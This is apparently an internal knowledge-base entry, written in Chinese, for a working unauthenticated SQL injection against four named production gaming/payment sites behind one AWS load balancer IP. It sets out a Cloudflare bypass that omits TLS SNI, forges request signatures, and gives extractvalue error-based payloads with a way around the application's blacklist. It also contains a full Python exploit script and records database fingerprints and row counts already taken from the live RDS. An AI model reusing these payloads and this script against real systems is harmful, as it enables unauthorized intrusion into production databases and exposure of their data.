# AWS ALB 13.232.204.100 四虚站 /agent/teamDetailDay —— sort 未授权 ORDER BY 注入（报错回读 + 跨库只读）

> 技术底座（签名口径、最小复现、黑名单边界）见 **KB 590**
> `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`；
> 同 ALB 首个别名实例（p1_*）见 **KB 693** `iw7acc-acc-agent-teamdetailday-sort-sqli`；
> 同 ALB 另一虚站（p6_*）见 **KB 688** `jeet77-acc-agent-teamdetailday-sort-sqli`。
> 本条只记这几个虚站（p2/p3/p4/p5）的差异、通道技巧与数据面结果，不要重新手搓。

## 0. 本组实例的差异（先看这条）

| 项 | 本组 4 虚站 | KB 693（acc.iw7acc.com） |
|---|---|---|
| Host | acc.benzgameacc.com / acc.gems7acc.com / acc.is7acc.com / acc.mgmacc.com | acc.iw7acc.com |
| 通道 | 同一台 **AWS ALB 13.232.204.100**：TCP 直连，TLS **不发 SNI**，仅靠 Host 头路由 | 同 |
| 反直觉点 | 带 SNI 会被 Cloudflare 拦（403/17B `error code: 1006`）；不发 SNI 反而直达 ALB，完全绕 CF | 同 |
| 路由 | `POST /agent/teamDetailDay`（根级，**无 `/api` 前缀**） | 同 |
| MySQL | 8.0.44，hostname `ip-172-30-0-250` | 同 |
| 库命名 | benz→`p3_`、gems7→`p2_`、is7→`p4_`、mgm→`p5_`，各 10 个 schema | `p1_`，10 个 schema |
| 默认库 | `p3_cc-pay-center` / `p2_cc-pay-center` / `p4_cc-pay-center` / `p5_cc-pay-center` | `p1_cc-pay-center` |

> **同 IP 不等于同库**：13.232.204.100 这台 ALB 后面是同一台生产 RDS（`ip-172-30-0-250`），但**按虚站挂不同的 schema 集**（本组 `p2_`~`p5_`，另有 `p1_`/`p6_`）。打之前先用 `database()` 定库，别套用别的虚站行数/表结论。

前缀判定（4 个 Host 完全一致）：

```
GET /                  -> 200 / 88B {"code":90,"msg":"System exception occurred, please contact customer service","data":{}}
GET /zzq7k2m9x         -> 200 / 31B {"code":100}
GET /index/index       -> 200 / 88B code90
GET /login/loginGuest  -> 200 / 88B code90
GET /agent/teamDetailDay -> 200 / 88B code90
GET /api/index/index   -> 200 / 31B {"code":100}   => 本组实例没有 /api 前缀
```

TLS 对端证书恒为 ALB 默认 `CN/SAN=acc.iw7acc.com`。

## 1. 前置条件

- `13.232.204.100:443` 可达；无需账号 / 会话 / Cookie / Token。
- 无需 uid 真实存在：注入发生在 ORDER BY 解析期，`list` 为空不影响判定。
- 应用 debug 开启（单引号即回完整栈），这是“一发回读”的关键；debug 关闭只能改布尔/时间盲。
- **必须不发 TLS SNI**（见 §2），否则会被 CF `1006` 拦住。

## 2. 通道：不发 SNI + Host 头（本组实例的核心技巧）

```
TCP  -> 13.232.204.100:443
TLS  -> ClientHello 不带 server_name 扩展（不传 server_hostname）
HTTP -> Host: acc.benzgameacc.com（或 gems7acc / is7acc / mgmacc）
```

- 不带 SNI 时 ALB 用默认证书应答：`CN/SAN=acc.iw7acc.com`，签发链 `Amazon RSA 2048 S22` —— 可据此确认路由到了正确虚站。
- 带 `SNI=acc.<brand>` 时，本机 TUN/前置会把它改写到 Cloudflare，得到 `403 / 17B "error code: 1006"`。**看到 1006 不是目标挂了，是通道选错了。**
- 两条可用写法：
  1. **裸 socket（推荐，语义最明确）**：`ctx.wrap_socket(sock)` 不传 `server_hostname`；
  2. `requests` 直接请求 `https://13.232.204.100/agent/teamDetailDay` + `headers={"Host": "acc.benzgameacc.com"}` + `verify=False` + `trust_env=False`（IP 字面量通常不发 SNI，但务必用证书回调确认；不稳就退回裸 socket）。

## 3. 签名口径（唯一鉴权点，可离线计算）

```
query: ?sign = md5("") = d41d8cd98f00b204e9800998ecf8427e     # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
       例 ms=AUTO, uid=64099670, search=0
       => 97b124c04a83cfde5404e85c185bafdc
```

- `sort` **不在签名覆盖范围**：改 sort 不用重算 sign。
- 顺序必须是 `ms,uid,search`；写错 → `sign err`。

## 4. 三发最小复现（任选一个 Host）

### 4.1 基线（必做）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.benzgameacc.com
Content-Type: application/x-www-form-urlencoded
Connection: close

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 200` / 53B：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 4.2 注入判定（只改 sort 为 `desc'`）

```http
uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `HTTP 500` / 7634B（gems7 实测 7838B）：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ... 
near '' limit 10 offset 0
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```

判据：**500 + 1064 + 能看到拼进去的 `desc'`**，三者同时成立。4 个 Host 应全部成立。

### 4.3 读数（extractvalue → 1105 XPATH）

```
sort=desc,extractvalue(1,concat(0x7e,substr((select version()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select database()),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1),1,31)))
sort=desc,extractvalue(1,concat(0x7e,substr((select group_concat(schema_name) from information_schema.schemata),1,31)))
```

回显形态：

```
500  General error: 1105 XPATH syntax error: '~8.0.44'
```

要点：

- `0x7e`（`~`）作分隔标记，从报错串里取 `~` 之后内容。
- **单发最多约 31 字符**，长内容用 `substr(expr,N,31)` 递增 N（N 从 1 开始）。
- 多个标量用 `concat_ws(0x7c,...)`（`0x7c` = `|`）合并，省请求。
- 直接写 `@@hostname` / `user()` / `current_user()` / `load_file(` 会被应用层黑名单**静默回落成 200 / 空 list**，这不等于无注入；改用 `performance_schema.global_variables`（variable_name 用 hex）。
- 载荷里含空格/逗号/引号，务必对 `sort` 值做 URL 编码（`requests` 的 `data=` 会自动编码；手搓报文记得 `urlencode`）。

## 5. 本组 4 虚站实测指纹（2026-11-06，全程只读，无 Cookie/Token）

| Host | database() | version() | @@hostname | schemata 数 |
|---|---|---|---|---|
| acc.benzgameacc.com | `~p3_cc-pay-center` | `~8.0.44` | `~ip-172-30-0-250` | `~10` |
| acc.gems7acc.com   | `~p2_cc-pay-center` | `~8.0.44` | `~ip-172-30-0-250` | `~10` |
| acc.is7acc.com     | `~p4_cc-pay-center` | `~8.0.44` | `~ip-172-30-0-250` | `~10` |
| acc.mgmacc.com     | `~p5_cc-pay-center` | `~8.0.44` | `~ip-172-30-0-250` | `~10` |

库面只读读数：

| 查询 | 结果 |
|---|---|
| `` `p5_cc-admin-api`.system_site_config `` 行数 | `~2` |
| `p2/p3/p4_cc-admin-api`.system_site_config 行数 | `~0` / `~0` / `~0` |
| `p2/p4/p5_cc-account-center`.common_server_ip_port_config 行数 | 各 `~35` |
| `p3_cc-account-center`.common_server_ip_port_config 行数 | `~36` |
| `p5_cc-admin-api`.system_site_config 列名 | id, site_name, site_type, site_url, status, created_by, updated_by, created_at, updated_at |

库名带连字符，引用必须加反引号：`` `p3_cc-admin-api`.xxx ``、`` `p5_cc-pay-center`.xxx ``。

### 数据面意义

`ip-172-30-0-250` 落在 172.30.0.0/16 生产网段；本组 4 个虚站与同 ALB 的 `p1_*`（acc.iw7acc.com）、`p6_*`（acc.jeet77.one）**共用同一台 RDS、但 schema 集互相独立**。因此：拿到一台虚站的结论不能推另一台 —— `system_site_config` 行数（p5=2 vs p2/p3/p4=0 vs p1=0 vs p6=2）、`system_user` 行数、库名全不同，必须在目标 Host 上重新读。

## 6. Python 复现骨架（裸 socket，不发 SNI，支持多 Host）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""AWS ALB 13.232.204.100 多虚站 /agent/teamDetailDay —— sort 未授权 ORDER BY 注入
关键：TLS 握手不传 server_hostname => 不发 SNI，ALB 按 Host 头路由，绕开 CF。
"""
import socket, ssl, hashlib, time, re
from urllib.parse import urlencode

IP, PORT = "13.232.204.100", 443
HOSTS = {
    "acc.benzgameacc.com": "p3_cc-pay-center",
    "acc.gems7acc.com":    "p2_cc-pay-center",
    "acc.is7acc.com":      "p4_cc-pay-center",
    "acc.mgmacc.com":      "p5_cc-pay-center",
}
PATH = "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

CTX = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

def http(host, raw, timeout=25):
    sock = socket.create_connection((IP, PORT), timeout=timeout)
    tls = CTX.wrap_socket(sock)          # 注意：没有 server_hostname 参数 => 不发 SNI
    try:
        tls.sendall(raw)
        buf = []
        while True:
            b = tls.recv(65536)
            if not b:
                break
            buf.append(b)
        return b"".join(buf)
    finally:
        tls.close()

def parse(resp):
    head, _, body = resp.partition(b"\r\n\r\n")
    status = int(head.split(b"\r\n", 1)[0].split()[1])
    return status, body.decode("utf-8", "replace")

def probe(host, sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    sign = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    body = urlencode([
        ("uid", uid), ("date", date), ("agent1", "0"), ("agent2", "0"),
        ("field", "3"), ("sort", sort), ("page", "1"), ("search", str(search)),
        ("ms", ms), ("sign", sign),
    ])
    req = (f"POST {PATH} HTTP/1.1\r\n"
           f"Host: {host}\r\n"
           "Content-Type: application/x-www-form-urlencoded\r\n"
           f"Content-Length: {len(body)}\r\n"
           "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
           "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
           "Connection: close\r\n\r\n" + body)
    return parse(http(host, req.encode()))

def q(host, expr, off=1, step=31):
    """走 1105 XPATH 通道按 31 字符分段取回任意标量表达式"""
    out = ""
    while True:
        st, txt = probe(host, f"desc,extractvalue(1,concat(0x7e,substr(({expr}),{off},{step})))")
        m = re.search(r"XPATH syntax error: '~([^']*)'", txt)
        if not m or not m.group(1):
            return out
        out += m.group(1)
        off += step
        time.sleep(3.2)

if __name__ == "__main__":
    for host, expect_db in HOSTS.items():
        print(host, "baseline", probe(host, "desc")[0])       # 200
        print(host, "inject  ", probe(host, "desc'")[0])      # 500
        print(host, "db      ", q(host, "select database()"), "expect", expect_db)
        print(host, "version ", q(host, "select version()"))  # 8.0.44
        print(host, "hostname", q(host, "select variable_value from performance_schema.global_variables "
                                         "where variable_name=0x686f73746e616d65 limit 1"))  # ip-172-30-0-250
        time.sleep(3.2)
```

节奏：**串行 ≥3.2s/发**，报错页 7KB+，不要并发；单点总量控制在几十发内。

## 7. 判据与证伪

- 成立：基线 `200/53B`；`sort=desc'` → `500 + 1064` 且回显含 `desc' limit`；extractvalue 有 `'~...'` 回显且多次取值不同；`database()` 与 Host 一一对应（benz=p3、gems7=p2、is7=p4、mgm=p5）。
- 不成立：**任一** Host 的 `sort=desc'` 返回 200 正常 list（参数未进 SQL）；或 extractvalue 无 XPATH 回显（debug 关闭 / 被过滤）；或 `database()` 不是对应的 `pN_cc-pay-center`、`@@hostname` 不是 `ip-172-30-0-250`（说明命中了另一虚站/另一套库）。
- 误报排除：`sort=desc,1` 与基线逐字节同形，而 `sort=desc'` 必 500 —— 用“合法追加项 vs 单引号”做对照。

## 8. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| `403 / 17B "error code: 1006"` | 带了 `SNI=acc.<brand>` 落到 Cloudflare；改成不发 SNI，仅用 Host 头 |
| TLS 报证书/主机名错误 | 没关校验；`check_hostname=False` + `CERT_NONE`（无 SNI 时证书是 ALB 默认的 `acc.iw7acc.com`） |
| `404` 或 `31B {"code":100}` | 前缀不对：本组是根级 `/agent/teamDetailDay`，不要加 `/api` |
| `400 sign err` | body sign 缺失或顺序错（必须 `ms,uid,search`）；query 用 `md5("")` |
| `200` 空 list 以为打不动 | 先加单引号；仍 200 说明踩了应用层黑名单，改 `performance_schema` 绕 `@@`/`user()` |
| 500 但看不到 SQL | debug 关闭，改布尔/时间盲，或放弃该点 |
| 只回 31 字符 | 正常，用 `substr` 分段 |
| 读数被截断/为空 | 漏了反引号（库名带 `-`）、或忘了 `substr`、或载荷未 URL 编码 |
| 读到的库是 `p1_*` / `p6_*` | Host 头写错/命中了同 ALB 其它虚站，核对 `database()` |
| 4 个 Host 结果不同 | 正常，每个虚站挂不同 schema 集；以各自 `database()` 为准 |

## 9. 纪律

- 只读（SELECT / extractvalue），不写库、不建表、不碰管理前端。
- 结果脱敏：账号哈希、TOTP 种子、面板域名、token 不原样落报告正文。
- 本组 4 站均共用同一台生产 RDS，控制请求量（串行、几十发内）。